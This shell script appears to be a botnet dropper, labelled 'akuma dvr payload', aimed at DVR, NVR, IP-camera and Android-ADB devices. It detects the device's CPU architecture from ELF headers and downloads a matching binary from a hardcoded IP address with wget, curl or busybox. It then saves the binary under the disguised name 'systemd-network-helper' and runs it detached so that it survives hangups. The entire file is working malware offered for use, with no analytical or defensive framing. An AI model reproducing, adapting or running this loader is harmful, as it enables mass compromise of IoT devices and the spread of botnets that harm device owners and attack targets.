#!/bin/sh
# ==========================================================
#  akuma dvr payload  (dvr.sh)
#  For DVR / NVR / IP-cam / Android-ADB devices.
#
#  - identifies the device type from an ELF executable
#  - downloads the matching binary from the new server:
#      http://104.233.0.23/bins/<name>
#  - runs it detached as systemd-network-helper.
# ==========================================================

PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/system/bin:/system/xbin:/vendor/bin:/data/local/tmp:$PATH"
export PATH

cd / 2>/dev/null || true

RUN_NAME="systemd-network-helper"
MIN_SIZE=100000

if [ -n "${BINS_URL:-}" ]; then
    BASE_LIST="$BINS_URL"
else
    BASE_LIST="http://104.233.0.23/bins"
fi

have() { command -v "$1" >/dev/null 2>&1; }
isnum() { case "$1" in ''|*[!0-9]*) return 1 ;; esac; return 0; }

TO=""
have timeout && TO="timeout 20"

elf_head() {
    _f="$1"
    [ -r "$_f" ] || return 1
    _h=""
    if have od; then
        _h=$(od -An -tx1 -N40 "$_f" 2>/dev/null | tr -d ' \t\r\n')
    fi
    if [ -z "$_h" ] && have hexdump; then
        _h=$(hexdump -n 40 -v -e '40/1 "%02x"' "$_f" 2>/dev/null | tr -d ' \t\r\n')
    fi
    [ -n "$_h" ] || return 1
    printf '%s' "$_h"
}

mips_is_n32() {
    _flags="$1"
    _da="$2"
    case "$_da" in
        01) _lb=$(printf '%s' "$_flags" | cut -c1-2); _b1=$(printf '%s' "$_flags" | cut -c3-4) ;;
        02) _lb=$(printf '%s' "$_flags" | cut -c7-8); _b1=$(printf '%s' "$_flags" | cut -c5-6) ;;
        *) return 1 ;;
    esac
    case "$_lb" in [0-9a-f][0-9a-f]) ;; *) return 1 ;; esac
    case "$_b1" in [0-9a-f][0-9a-f]) ;; *) return 1 ;; esac
    [ $((0x$_lb & 0x20)) -ne 0 ] || return 1
    [ $((0x$_b1 & 0x10)) -eq 0 ] || return 1
    return 0
}

elf_arch() {
    for _f in "$@"; do
        _h=$(elf_head "$_f") || continue
        case "$_h" in 7f454c46*) ;; *) continue ;; esac
        [ ${#_h} -ge 80 ] || continue
        _cl=$(printf '%s' "$_h" | cut -c9-10)
        _da=$(printf '%s' "$_h" | cut -c11-12)
        _mc=$(printf '%s' "$_h" | cut -c37-40)
        _fl=$(printf '%s' "$_h" | cut -c73-80)
        case "$_da:$_mc" in
            01:0300|02:0003) echo px86; return 0 ;;
            01:3e00|02:003e) echo x86_64; return 0 ;;
            01:b700|02:00b7) echo arm64; return 0 ;;
            01:2800|02:0028) echo parm; return 0 ;;
            01:1400|02:0014|01:1500|02:0015) echo pppc; return 0 ;;
            01:0400|02:0004) echo pm68k; return 0 ;;
            01:2a00|02:002a) echo psh4; return 0 ;;
            01:0200|02:0002|01:1200|02:0012|01:2b00|02:002b) echo pspc; return 0 ;;
            01:5d00|02:005d|01:c300|02:00c3) echo arc; return 0 ;;
            01:0800) echo pmpsl; return 0 ;;
            02:0008)
                if [ "$_cl" = "01" ]; then
                    if mips_is_n32 "$_fl" "$_da"; then echo pmps64; return 0; fi
                    echo pmips; return 0
                fi
                echo pmps64; return 0 ;;
            01:f300|02:00f3)
                if [ "$_cl" = "02" ]; then echo riscv64; else echo riscv32; fi
                return 0 ;;
        esac
    done
    return 1
}

uname_arch() {
    case "$1" in
        x86_64|amd64|x64) echo x86_64 ;;
        i486) echo px86 ;;
        i586) echo px86 ;;
        i686|i386) echo px86 ;;
        armv4l|armv4) echo parm ;;
        armv5*) echo parm5 ;;
        armv6*) echo parm6 ;;
        armv7*|armv8l|arm8l) echo parm7 ;;
        aarch64|arm64) echo arm64 ;;
        mipsel|mipsle|mips64el|mips64le) echo pmpsl ;;
        mips64|mipsn32) echo pmps64 ;;
        mips|mips32) echo pmips ;;
        ppc|powerpc|ppc64|powerpc64|ppc64le) echo pppc ;;
        m68k) echo pm68k ;;
        sh4|sh4a|sh3) echo psh4 ;;
        sparc|sparc64|sparcv9) echo pspc ;;
        riscv32) echo riscv32 ;;
        riscv64) echo riscv64 ;;
        arc*) echo arc ;;
        *) echo "" ;;
    esac
}

detect() {
    U=$(uname -m 2>/dev/null | tr 'A-Z' 'a-z' | tr -d ' \t\r\n')
    E=$(elf_arch /proc/self/exe /bin/sh /bin/busybox /usr/bin/busybox \
        /system/bin/sh /system/bin/toybox /system/bin/busybox \
        /system/xbin/busybox /system/bin/mksh)
    case "$E" in
        "") uname_arch "$U" ;;
        parm)
            case "$U" in
                armv5*) echo parm5 ;;
                armv6*) echo parm6 ;;
                armv7*|armv8l|arm8l|aarch64|arm64) echo parm7 ;;
                *) echo parm ;;
            esac ;;
        px86)
            case "$U" in
                *) echo px86 ;;
            esac ;;
        *) echo "$E" ;;
    esac
}

ARCH=$(detect)

if [ -z "$ARCH" ]; then
    echo "[!] unknown device type"
    exit 1
fi

echo "[+] device type: $ARCH"

if [ "${DRY_RUN:-0}" = "1" ]; then
    _first=$(printf '%s' "$BASE_LIST" | cut -d' ' -f1)
    echo "[dry] device=$ARCH url=$_first/$ARCH"
    exit 0
fi

fetch() {
    rm -f "$2" 2>/dev/null
    if have wget; then
        $TO wget -q -O "$2" "$1" 2>/dev/null
    fi
    if [ ! -s "$2" ] && have curl; then
        $TO curl -s -o "$2" "$1" 2>/dev/null
    fi
    if [ ! -s "$2" ] && have busybox; then
        $TO busybox wget -q -O "$2" "$1" 2>/dev/null
    fi
}

OUT=""
for d in /usr/bin /usr/local/bin /data/local/tmp /var/lib /var/tmp /dev/shm /tmp; do
    [ -d "$d" ] || continue
    [ -w "$d" ] || continue
    tmp="$d/.dvr_dl.tmp"
    for base in $BASE_LIST; do
        url="$base/$ARCH"
        fetch "$url" "$tmp"
        sz=$(wc -c < "$tmp" 2>/dev/null | tr -d ' \t\r\n')
        if isnum "$sz" && [ "$sz" -ge "$MIN_SIZE" ]; then
            out="$d/$RUN_NAME"
            chmod 755 "$tmp" 2>/dev/null
            if mv -f "$tmp" "$out" 2>/dev/null || cp -f "$tmp" "$out" 2>/dev/null; then
                rm -f "$tmp" 2>/dev/null
                OUT="$out"
                break
            fi
        fi
        rm -f "$tmp" 2>/dev/null
    done
    [ -n "$OUT" ] && break
done

if [ -z "$OUT" ]; then
    echo "[!] download failed: $ARCH ($BASE_LIST)"
    exit 1
fi

echo "[+] running $OUT"

( trap '' HUP 2>/dev/null; exec "$OUT" ) </dev/null >/dev/null 2>&1 &

exit 0